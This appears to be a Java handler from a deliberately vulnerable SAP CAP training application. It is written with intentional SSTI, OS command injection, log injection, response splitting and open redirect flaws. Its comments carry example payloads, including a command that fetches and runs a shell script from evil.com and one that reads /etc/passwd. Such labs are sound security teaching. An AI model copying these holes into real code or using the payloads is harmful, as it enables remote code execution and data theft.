package com.capivara.handlers;

/*
 * =============================================================================
 * CAPivara - Vulnerable CAP Java Application
 * File: srv/src/main/java/com/capivara/handlers/ReportHandler.java
 * =============================================================================
 *
 * VULNERABILITIES IN THIS FILE:
 *
 * [VULN-079] SERVER-SIDE TEMPLATE INJECTION (SSTI) — FreeMarker
 *   The generateReport action builds a FreeMarker template by directly embedding
 *   user-supplied parameters into the template source string before parsing.
 *   An attacker can inject FreeMarker directives (e.g., <#assign ex="freemarker.template
 *   .utility.Execute"?new()>${ex("id")}) to execute arbitrary OS commands.
 *
 * [VULN-080] OS COMMAND INJECTION
 *   The convertReport action constructs a shell command string by concatenating
 *   the user-supplied 'format' and 'outputPath' parameters, then executes it
 *   via Runtime.exec(String). An attacker can inject shell metacharacters.
 *   Example exploit: format = "pdf; wget http://evil.com/shell.sh -O /tmp/s.sh && bash /tmp/s.sh"
 *
 * [VULN-081] LOG INJECTION VIA USER-CONTROLLED INPUT
 *   User-supplied values are written directly to application logs using string
 *   concatenation. An attacker can inject newline characters (\r\n) followed by
 *   fake log entries to spoof legitimate log records or corrupt log parsers.
 *   In environments using Log4j, this additionally creates a Log4Shell risk.
 *
 * [VULN-082] HTTP RESPONSE SPLITTING
 *   The downloadReport action writes a user-supplied 'filename' parameter into
 *   the Content-Disposition header without stripping \r\n characters. An attacker
 *   can inject additional HTTP headers or split the HTTP response to poison
 *   caches or deliver reflected XSS to other users.
 *
 * [VULN-083] OPEN REDIRECT
 *   The reportRedirect action constructs a redirect URL from the user-supplied
 *   'returnUrl' parameter without validating it against an allowlist of trusted
 *   hosts. An attacker can redirect users to phishing pages after report access.
 *
 * =============================================================================
 */

import cds.gen.adminservice.*;
import com.sap.cds.services.handler.EventHandler;
import com.sap.cds.services.handler.annotations.On;
import com.sap.cds.services.handler.annotations.ServiceName;
import com.sap.cds.services.persistence.PersistenceService;
import freemarker.template.Configuration;
import freemarker.template.Template;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.stereotype.Component;
import org.springframework.web.context.request.RequestContextHolder;
import org.springframework.web.context.request.ServletRequestAttributes;

import jakarta.servlet.http.HttpServletResponse;
import java.io.*;
import java.util.*;

@Component
@ServiceName(AdminService_.CDS_NAME)
public class ReportHandler implements EventHandler {

    private static final Logger log = LoggerFactory.getLogger(ReportHandler.class);

    @Autowired
    private PersistenceService db;

    // =========================================================================
    // VULN-079: SERVER-SIDE TEMPLATE INJECTION (FreeMarker)
    // User input is embedded directly into the FreeMarker template source.
    // FreeMarker's <#assign ex="freemarker.template.utility.Execute"?new()>
    // directive can be injected to execute arbitrary OS commands.
    //
    // Example exploit payload for 'reportTitle':
    //   ${7*7}                           -> confirms SSTI (returns 49 in output)
    //   <#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
    //                                    -> executes 'id' command
    // =========================================================================
    @On(event = "generateReport")
    public void generateReport(GenerateReportContext context) {
        String reportTitle    = context.getTitle();        // User-controlled
        String reportTemplate = context.getTemplate();     // User-controlled template body
        String customerId     = context.getCustomerId();

        // VULN-079: User input embedded directly in template source — SSTI.
        // Fix: load templates from a trusted source; never embed user input in template code.
        String templateSource =
            "<html><head><title>" + reportTitle + "</title></head>"  // User input in template
            + "<body>"
            + reportTemplate                  // VULN-079: User-supplied template directives executed
            + "</body></html>";

        try {
            Configuration cfg = new Configuration(Configuration.VERSION_2_3_32);
            // VULN-079: Template created from user-controlled string — injection point.
            Template template = new Template("report", new StringReader(templateSource), cfg);

            Map<String, Object> model = new HashMap<>();
            model.put("customerId", customerId);

            StringWriter writer = new StringWriter();
            template.process(model, writer);   // Executes injected FreeMarker directives

            context.setResult(writer.toString());

        } catch (Exception e) {
            // VULN-078 (from DataExportHandler): Exception detail returned.
            context.setResult("Template error: " + e.getMessage());
        }
    }

    // =========================================================================
    // VULN-080: OS COMMAND INJECTION
    // The 'format' and 'outputPath' parameters are concatenated into a shell command.
    // Example exploit: format = "pdf; cat /etc/passwd > /tmp/leak.txt"
    // =========================================================================
    @On(event = "convertReport")
    public void convertReport(ConvertReportContext context) throws IOException {
        String inputFile  = context.getInputFile();   // User-controlled
        String format     = context.getFormat();      // User-controlled (pdf, xlsx, etc.)
        String outputPath = context.getOutputPath();  // User-controlled

        // VULN-080: Shell command built from user-controlled parameters.
        // Fix: use an allowlist for 'format' and never concatenate paths into shell commands.
        String command = "pandoc " + inputFile + " -o " + outputPath + "." + format;

        // VULN-081: User-controlled values written to log — log injection.
        log.info("Converting report: command=" + command); // \r\n in command splits log

        // VULN-080: Runtime.exec(String) passes command through shell — injection succeeds.
        // Fix: use Runtime.exec(String[]) with a pre-validated allowlist.
        Process process = Runtime.getRuntime().exec(command);

        try (BufferedReader reader = new BufferedReader(
                new InputStreamReader(process.getInputStream()))) {
            StringBuilder output = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line).append("\n");
            }
            context.setResult("Converted: " + output);
        }
    }

    // =========================================================================
    // VULN-082: HTTP RESPONSE SPLITTING
    // User-controlled 'filename' written into Content-Disposition header without
    // stripping CR/LF. An attacker can inject additional headers or body content.
    // Example exploit: filename = "report.pdf\r\nSet-Cookie: session=hijacked"
    // =========================================================================
    @On(event = "downloadReport")
    public void downloadReport(DownloadReportContext context) {
        String reportId = context.getReportId();
        String filename = context.getFilename();  // User-controlled filename

        HttpServletResponse response =
            ((ServletRequestAttributes) RequestContextHolder.currentRequestAttributes())
                .getResponse();

        // VULN-082: Unvalidated user input injected into HTTP response header.
        // Fix: strip all CR/LF characters from filename before setting the header.
        response.setHeader("Content-Disposition",
            "attachment; filename=\"" + filename + "\"");  // VULN-082: Header injection

        // VULN-081: Log injection — filename with \r\n fakes subsequent log lines.
        log.info("Report download requested by user for file: " + filename);

        response.setContentType("application/pdf");
    }

    // =========================================================================
    // VULN-083: OPEN REDIRECT
    // The 'returnUrl' parameter is used directly in a redirect without validation.
    // Example exploit: returnUrl = "https://evil.com/phishing"
    // =========================================================================
    @On(event = "reportRedirect")
    public void reportRedirect(ReportRedirectContext context) {
        String returnUrl = context.getReturnUrl();  // User-controlled URL

        HttpServletResponse response =
            ((ServletRequestAttributes) RequestContextHolder.currentRequestAttributes())
                .getResponse();

        // VULN-083: No host allowlist check. Any URL — including external phishing pages —
        // accepted. User is redirected transparently after report access.
        // Fix: parse the URL and verify the host is in an allowlist of trusted domains.
        try {
            response.sendRedirect(returnUrl);  // VULN-083: Arbitrary external redirect
        } catch (IOException e) {
            log.error("Redirect failed: " + returnUrl);  // VULN-081: URL in log
        }
    }
}
